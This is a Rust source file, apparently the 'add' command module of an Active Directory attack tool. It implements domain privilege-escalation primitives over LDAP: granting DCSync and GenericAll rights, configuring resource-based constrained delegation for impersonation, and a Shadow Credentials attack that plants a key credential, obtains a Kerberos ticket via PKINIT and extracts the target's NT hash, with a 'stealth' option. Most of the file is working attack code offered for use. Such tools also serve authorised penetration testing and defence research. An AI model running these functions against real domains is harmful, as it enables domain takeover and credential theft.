use clap::Subcommand;


use crate::connection::ConnectionHandler;
use crate::formatters::access_control;
use crate::formatters::ldap_types::Sid;
use crate::utils;

#[derive(Subcommand)]
pub enum AddCommand {
    /// Add new computer
    Computer {
        /// Computer name (without trailing $)
        hostname: String,
        /// Password for computer
        newpass: String,
        /// Organizational Unit for computer
        #[arg(long, default_value = "DefaultOU")]
        ou: String,
    },
    /// Add a new user
    User {
        /// sAMAccountName for new user
        #[arg(name = "sAMAccountName")]
        sam: String,
        /// Password for new user
        newpass: String,
        /// Organizational Unit for new user
        #[arg(long, default_value = "DefaultOU")]
        ou: String,
    },
    /// Add DCSync right on domain to provided trustee
    Dcsync {
        /// sAMAccountName, DN or SID of the trustee
        trustee: String,
    },
    /// Give full control to trustee on target and descendants
    GenericAll {
        /// sAMAccountName, DN or SID of the target
        target: String,
        /// sAMAccountName, DN or SID of the trustee
        trustee: String,
    },
    /// Add a new member to a group
    GroupMember {
        /// sAMAccountName, DN or SID of the group
        group: String,
        /// sAMAccountName, DN or SID of the member
        member: String,
    },
    /// Add Resource Based Constraint Delegation
    Rbcd {
        /// sAMAccountName, DN or SID of the target
        target: String,
        /// sAMAccountName, DN or SID of the service account
        service: String,
    },
    /// Add a new DNS record
    DnsRecord {
        /// Hostname for the record
        name: String,
        /// DNS record data (IP, hostname, etc.)
        data: String,
        /// DNS record type
        #[arg(long, default_value = "A")]
        dnstype: String,
        /// DNS zone
        #[arg(long, default_value = "CurrentDomain")]
        zone: String,
        /// TTL in seconds
        #[arg(long, default_value_t = 300)]
        ttl: u32,
    },
    /// Add Key Credentials to target (Shadow Credentials)
    ShadowCredentials {
        /// sAMAccountName, DN or SID of the target
        target: String,
        /// Output path prefix for PFX/PEM files (default: target name)
        #[arg(long)]
        path: Option<String>,
        /// Save PFX only, skip PKINIT + UnPAC-the-hash
        #[arg(long, default_value_t = false)]
        stealth: bool,
    },
    /// Add property flags to userAccountControl
    Uac {
        /// sAMAccountName, DN or SID of the target
        target: String,
        /// UAC flag names to add
        #[arg(short)]
        f: Vec<String>,
    },
}

pub async fn run(cmd: &AddCommand, conn: &mut ConnectionHandler) -> anyhow::Result<()> {
    match cmd {
        AddCommand::Computer {
            hostname,
            newpass,
            ou,
        } => add_computer(conn, hostname, newpass, ou).await,
        AddCommand::User { sam, newpass, ou } => add_user(conn, sam, newpass, ou).await,
        AddCommand::Dcsync { trustee } => add_dcsync(conn, trustee).await,
        AddCommand::GenericAll { target, trustee } => add_generic_all(conn, target, trustee).await,
        AddCommand::GroupMember { group, member } => add_group_member(conn, group, member).await,
        AddCommand::Rbcd { target, service } => add_rbcd(conn, target, service).await,
        AddCommand::DnsRecord {
            name,
            data,
            dnstype,
            zone: _,
            ttl: _,
        } => {
            println!("add dnsRecord: {} {} {} (not yet fully implemented)", name, dnstype, data);
            anyhow::bail!("add dnsRecord requires binary DNS record building — not yet implemented")
        }
        AddCommand::ShadowCredentials { target, path, stealth } => {
            add_shadow_credentials(conn, target, path.as_deref(), *stealth).await
        }
        AddCommand::Uac { target, f } => add_uac(conn, target, f).await,
    }
}

async fn add_computer(
    conn: &mut ConnectionHandler,
    hostname: &str,
    newpass: &str,
    ou: &str,
) -> anyhow::Result<()> {
    let ldap = conn.ldap().await?;

    let container = if ou == "DefaultOU" {
        format!("CN=Computers,{}", ldap.domain_nc)
    } else {
        ou.to_string()
    };

    let dn = format!("CN={},{}", hostname, container);
    let sam = format!("{}$", hostname);
    let dns_name = format!("{}.{}", hostname, ldap.domain_name);
    let encoded_pass = crate::commands::set::encode_password(newpass);
    let spns = vec![
        format!("HOST/{}", hostname),
        format!("HOST/{}", dns_name),
        format!("RestrictedKrbHost/{}", hostname),
        format!("RestrictedKrbHost/{}", dns_name),
    ];

    let b = |s: &str| s.as_bytes().to_vec();
    ldap.add_entry_bin(
        &dn,
        vec![
            (
                "objectClass",
                vec![b("top"), b("person"), b("organizationalPerson"), b("user"), b("computer")],
            ),
            ("dnsHostName", vec![b(&dns_name)]),
            ("userAccountControl", vec![b("4096")]),
            ("servicePrincipalName", spns.iter().map(|s| b(s)).collect()),
            ("sAMAccountName", vec![b(&sam)]),
            ("unicodePwd", vec![encoded_pass]),
        ],
    )
    .await?;

    println!("{}$ created", hostname);
    Ok(())
}

async fn add_user(
    conn: &mut ConnectionHandler,
    sam: &str,
    newpass: &str,
    ou: &str,
) -> anyhow::Result<()> {
    let ldap = conn.ldap().await?;

    let container = if ou == "DefaultOU" {
        format!("CN=Users,{}", ldap.domain_nc)
    } else {
        ou.to_string()
    };

    let dn = format!("CN={},{}", sam, container);
    let encoded_pass = crate::commands::set::encode_password(newpass);

    let b = |s: &str| s.as_bytes().to_vec();
    ldap.add_entry_bin(
        &dn,
        vec![
            (
                "objectClass",
                vec![b("top"), b("person"), b("organizationalPerson"), b("user")],
            ),
            ("distinguishedName", vec![b(&dn)]),
            ("sAMAccountName", vec![b(sam)]),
            ("userAccountControl", vec![b("544")]),
            ("unicodePwd", vec![encoded_pass]),
        ],
    )
    .await?;

    println!("{} created", sam);
    Ok(())
}

async fn add_group_member(
    conn: &mut ConnectionHandler,
    group: &str,
    member: &str,
) -> anyhow::Result<()> {
    let ldap = conn.ldap().await?;

    let member_value = if member.to_lowercase().starts_with("s-1-") {
        format!("<SID={}>", member)
    } else {
        ldap.dn_resolve(member).await?
    };

    let group_dn = ldap.dn_resolve(group).await?;
    ldap.modify_add(&group_dn, "member", vec![&member_value])
        .await?;

    println!("{} added to {}", member, group);
    Ok(())
}

async fn add_uac(
    conn: &mut ConnectionHandler,
    target: &str,
    flags: &[String],
) -> anyhow::Result<()> {
    use crate::formatters::access_control::UacFlags;

    let ldap = conn.ldap().await?;
    let dn = ldap.dn_resolve(target).await?;

    // Read current UAC
    let entries = ldap
        .search(&dn, "(objectClass=*)", crate::network::LdapScope::Base, vec!["userAccountControl"])
        .await?;

    let old_uac: u32 = entries
        .first()
        .and_then(|e| e.attrs.get("userAccountControl"))
        .and_then(|v| v.first())
        .and_then(|v| v.parse().ok())
        .unwrap_or(0);

    let mut new_uac = old_uac;
    for flag_name in flags {
        if let Some(flag) = UacFlags::parse_name(flag_name) {
            new_uac |= flag.bits();
        } else {
            anyhow::bail!("Unknown UAC flag: {}", flag_name);
        }
    }

    ldap.modify_replace(&dn, "userAccountControl", vec![&new_uac.to_string()])
        .await?;

    println!("{:?} property flags added to {}'s userAccountControl", flags, target);
    Ok(())
}

async fn add_dcsync(
    conn: &mut ConnectionHandler,
    trustee: &str,
) -> anyhow::Result<()> {
    let ldap = conn.ldap().await?;
    let domain_nc = ldap.domain_nc.clone();

    let trustee_sid_str = ldap.resolve_sid(trustee).await?;
    let trustee_sid = Sid::from_string(&trustee_sid_str)?;

    let mut sd = ldap.get_sd(&domain_nc, "nTSecurityDescriptor", access_control::DACL_SECURITY_INFORMATION).await?;

    let mask = access_control::AccessMask::DS_CONTROL_ACCESS.bits();
    utils::add_right(&mut sd, &trustee_sid, mask, None);

    ldap.set_sd(&domain_nc, "nTSecurityDescriptor", &sd, access_control::DACL_SECURITY_INFORMATION).await?;

    println!("{} is now able to DCSync", trustee);
    Ok(())
}

async fn add_generic_all(
    conn: &mut ConnectionHandler,
    target: &str,
    trustee: &str,
) -> anyhow::Result<()> {
    let ldap = conn.ldap().await?;

    let trustee_sid_str = ldap.resolve_sid(trustee).await?;
    let trustee_sid = Sid::from_string(&trustee_sid_str)?;

    let mut sd = ldap.get_sd(target, "nTSecurityDescriptor", access_control::DACL_SECURITY_INFORMATION).await?;

    let mask = access_control::AccessMask::FULL_CONTROL.bits();
    utils::add_right(&mut sd, &trustee_sid, mask, None);

    ldap.set_sd(target, "nTSecurityDescriptor", &sd, access_control::DACL_SECURITY_INFORMATION).await?;

    println!("{} has now GenericAll on {}", trustee, target);
    Ok(())
}

async fn add_rbcd(
    conn: &mut ConnectionHandler,
    target: &str,
    service: &str,
) -> anyhow::Result<()> {
    let ldap = conn.ldap().await?;

    let service_sid_str = ldap.resolve_sid(service).await?;
    let service_sid = Sid::from_string(&service_sid_str)?;

    // RBCD uses msDS-AllowedToActOnBehalfOfOtherIdentity with no SDFlags control (flag=0)
    let mut sd = ldap.get_sd(target, "msDS-AllowedToActOnBehalfOfOtherIdentity", 0).await?;

    let mask = access_control::AccessMask::DS_CONTROL_ACCESS.bits();
    utils::add_right(&mut sd, &service_sid, mask, None);

    let dn = ldap.dn_resolve(target).await?;
    let sd_bytes = sd.to_bytes();
    ldap.modify_replace_bin(&dn, "msDS-AllowedToActOnBehalfOfOtherIdentity", vec![sd_bytes]).await?;

    println!("{} can now impersonate users on {} via S4U2Proxy", service, target);
    Ok(())
}

async fn add_shadow_credentials(
    conn: &mut ConnectionHandler,
    target: &str,
    path: Option<&str>,
    stealth: bool,
) -> anyhow::Result<()> {
    use crate::network::kerberos::keycredential::KeyCredential;

    let domain = conn.conf.domain.clone();
    let dc_ip = conn.conf.dc_ip.clone();
    let host = conn.conf.host.clone();
    let ldap = conn.ldap().await?;

    // Resolve target DN and sAMAccountName
    let dn = ldap.dn_resolve(target).await?;
    let entries = ldap
        .search(
            &dn,
            "(objectClass=*)",
            crate::network::LdapScope::Base,
            vec!["sAMAccountName"],
        )
        .await?;
    let sam = entries
        .first()
        .and_then(|e| e.attrs.get("sAMAccountName"))
        .and_then(|v| v.first())
        .map(|s| s.to_string())
        .unwrap_or_else(|| target.to_string());

    // Determine output path
    let base_path = match path {
        Some(p) => p.to_string(),
        None => {
            let clean = sam.trim_end_matches('$');
            let mut rng_suffix = [0u8; 2];
            getrandom::fill(&mut rng_suffix).expect("getrandom");
            format!("{}_{}", clean, hex::encode(rng_suffix))
        }
    };

    // Generate KeyCredential (need domain for UPN in cert SAN)
    let cred = KeyCredential::generate(&sam, &domain)
        .map_err(|e| anyhow::anyhow!("KeyCredential generation failed: {}", e))?;

    println!(
        "KeyCredential generated with SHA256 of RSA key: {}",
        cred.key_id_hex()
    );

    // Read current msDS-KeyCredentialLink values
    let current_entries = ldap
        .search(
            &dn,
            "(objectClass=*)",
            crate::network::LdapScope::Base,
            vec!["msDS-KeyCredentialLink"],
        )
        .await?;
    let mut current_keys: Vec<String> = current_entries
        .first()
        .and_then(|e| e.attrs.get("msDS-KeyCredentialLink"))
        .cloned()
        .unwrap_or_default();

    // Append our new credential
    let dn_binary = cred.to_dn_binary_string(&dn);
    current_keys.push(dn_binary.clone());

    // Write back
    let values: Vec<&str> = current_keys.iter().map(|s| s.as_str()).collect();
    ldap.modify_replace(&dn, "msDS-KeyCredentialLink", values)
        .await?;

    println!("msDS-KeyCredentialLink updated on {}", target);

    if stealth {
        // Save PFX and PEM, skip PKINIT
        let pfx_path = cred
            .save_pfx(&base_path)
            .map_err(|e| anyhow::anyhow!("{}", e))?;
        println!("PFX saved: {}", pfx_path);

        let (cert_path, key_path) = cred
            .save_pem(&base_path)
            .map_err(|e| anyhow::anyhow!("{}", e))?;
        println!("Certificate: {}", cert_path);
        println!("Private key: {}", key_path);
    } else {
        // Try PKINIT to get TGT + NT hash
        let kdc_ip = if dc_ip.is_empty() { host.clone() } else { dc_ip.clone() };

        println!("Attempting PKINIT with generated certificate...");
        match crate::network::kerberos::pkinit::get_tgt_pkinit(
            &cred.cert_der,
            &cred.privkey_der,
            &sam,
            &domain,
            &kdc_ip,
        )
        .await
        {
            Ok((tgt, truncated_key, _)) => {
                // Save ccache
                let ccache_path = format!("{}.ccache", base_path);
                if let Err(e) = save_tgt_ccache(&tgt, &sam, &domain, &ccache_path) {
                    eprintln!("Warning: could not save ccache: {}", e);
                } else {
                    println!("TGT saved: {}", ccache_path);
                }

                // U2U to extract NT hash (UnPAC-the-hash)
                match crate::network::kerberos::pkinit::u2u_get_nt_hash(
                    &tgt,
                    &truncated_key,
                    &sam,
                    &kdc_ip,
                )
                .await
                {
                    Ok(creds) if !creds.is_empty() => {
                        for (cred_type, hash) in &creds {
                            println!("{} hash for {}: {}", cred_type, sam, hash);
                        }
                    }
                    Ok(_) => {
                        println!("No NT hash in PAC — PFX saved for manual extraction");
                        let pfx_path = cred
                            .save_pfx(&base_path)
                            .map_err(|e| anyhow::anyhow!("{}", e))?;
                        println!("PFX saved: {}", pfx_path);
                    }
                    Err(e) => {
                        eprintln!("U2U NT hash extraction failed: {}", e);
                        let pfx_path = cred
                            .save_pfx(&base_path)
                            .map_err(|e| anyhow::anyhow!("{}", e))?;
                        println!("PFX saved: {}", pfx_path);
                    }
                }
            }
            Err(e) => {
                eprintln!("PKINIT failed: {}", e);
                eprintln!("The DC may not have a CA or PKINIT may not be enabled.");
                // Always save PFX on PKINIT failure
                let pfx_path = cred
                    .save_pfx(&base_path)
                    .map_err(|e| anyhow::anyhow!("{}", e))?;
                println!("PFX saved: {}", pfx_path);

                let (cert_path, key_path) = cred
                    .save_pem(&base_path)
                    .map_err(|e| anyhow::anyhow!("{}", e))?;
                println!("Certificate: {}", cert_path);
                println!("Private key: {}", key_path);
                println!("Retry PKINIT manually on a KDC with a CA");
            }
        }
    }

    Ok(())
}

fn save_tgt_ccache(
    tgt: &crate::network::kerberos::client::Tgt,
    username: &str,
    domain: &str,
    path: &str,
) -> Result<(), String> {
    // Minimal ccache v4 file for the TGT
    let realm = domain.to_uppercase();
    let ticket_der =
        picky_asn1_der::to_vec(&tgt.ticket).map_err(|e| format!("ticket encode: {}", e))?;

    let mut out = Vec::new();

    // File format version: 0x0504
    out.extend_from_slice(&[0x05, 0x04]);

    // Header length: 0 (no headers)
    out.extend_from_slice(&0u16.to_be_bytes());

    // Default principal: client
    write_ccache_principal(&mut out, 1, &realm, &[username]);

    // One credential entry
    // client principal
    write_ccache_principal(&mut out, 1, &realm, &[username]);
    // server principal (krbtgt/REALM@REALM)
    write_ccache_principal(&mut out, 2, &realm, &["krbtgt", &realm]);

    // keyblock: enctype(u16) + data_len(u32) + data
    let etype_u16 = tgt.session_key.enctype as u16;
    out.extend_from_slice(&etype_u16.to_be_bytes());
    out.extend_from_slice(&(tgt.session_key.contents.len() as u32).to_be_bytes());
    out.extend_from_slice(&tgt.session_key.contents);

    // authtime, starttime, endtime, renew_till (all as Unix timestamps)
    let now = std::time::SystemTime::now()
        .duration_since(std::time::UNIX_EPOCH)
        .unwrap()
        .as_secs() as u32;
    let end = now + 36000; // 10 hours
    out.extend_from_slice(&now.to_be_bytes()); // authtime
    out.extend_from_slice(&now.to_be_bytes()); // starttime
    out.extend_from_slice(&end.to_be_bytes()); // endtime
    out.extend_from_slice(&end.to_be_bytes()); // renew_till

    // is_skey
    out.push(0);

    // ticket_flags (forwardable, renewable, proxiable)
    out.extend_from_slice(&0x40e10000u32.to_be_bytes());

    // addresses (0)
    out.extend_from_slice(&0u32.to_be_bytes());

    // authdata (0)
    out.extend_from_slice(&0u32.to_be_bytes());

    // ticket (DER)
    out.extend_from_slice(&(ticket_der.len() as u32).to_be_bytes());
    out.extend_from_slice(&ticket_der);

    // second_ticket (0)
    out.extend_from_slice(&0u32.to_be_bytes());

    std::fs::write(path, &out).map_err(|e| format!("write ccache: {}", e))?;
    Ok(())
}

fn write_ccache_principal(out: &mut Vec<u8>, name_type: u32, realm: &str, components: &[&str]) {
    out.extend_from_slice(&name_type.to_be_bytes());
    out.extend_from_slice(&(components.len() as u32).to_be_bytes());
    // realm
    out.extend_from_slice(&(realm.len() as u32).to_be_bytes());
    out.extend_from_slice(realm.as_bytes());
    // components
    for c in components {
        out.extend_from_slice(&(c.len() as u32).to_be_bytes());
        out.extend_from_slice(c.as_bytes());
    }
}
